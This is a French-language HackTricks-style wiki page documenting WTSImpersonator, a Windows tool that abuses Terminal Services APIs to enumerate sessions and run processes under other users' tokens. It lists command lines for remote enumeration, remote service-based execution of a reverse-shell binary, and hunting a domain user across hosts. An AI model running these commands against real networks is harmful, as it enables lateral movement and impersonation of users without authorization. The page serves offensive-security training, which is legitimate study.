# <span class="translation-source-anchor" id="wts-impersonator"></span>Imposteur WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, par Omri Baso, utilise les API Windows Terminal Services exposées via le canal nommé RPC `\\pipe\LSM_API_service` pour énumérer les sessions ouvertes et démarrer un processus avec le jeton d’un utilisateur sélectionné. Il prend en charge l’énumération et l’exécution locales, ainsi que les flux de travail distants basés sur un service.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Fonctionnalités principales

Son flux d’exécution local utilise la séquence d’API suivante :<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Modules et utilisation

- **Énumérer les utilisateurs :** L’outil peut énumérer les sessions sur l’hôte local ou un hôte distant.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - À distance, indiquez une adresse IP ou un nom d’hôte :
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Exécuter des commandes :** Les modules `exec` et `exec-remote` nécessitent un contexte de service. Microsoft indique que `WTSQueryUserToken` exige que l’appelant s’exécute en tant que `LocalSystem` avec le privilège `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Exécution locale de commandes :
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec peut lancer une invite de commandes `LocalSystem` pour les tests :
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Exécution de commandes à distance :** Le mode distant crée un service sur la cible selon un flux de travail similaire à celui de PsExec et nécessite donc les droits permettant d’installer et de démarrer ce service.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Recherche d’utilisateurs :** Le module `user-hunter` parcourt une liste d’hôtes à la recherche de la session d’un utilisateur donné et tente d’exécuter le programme fourni dans ce contexte.<sup>[[1]](#references)</sup>
  - Exemple d’utilisation :
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft : fonction `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
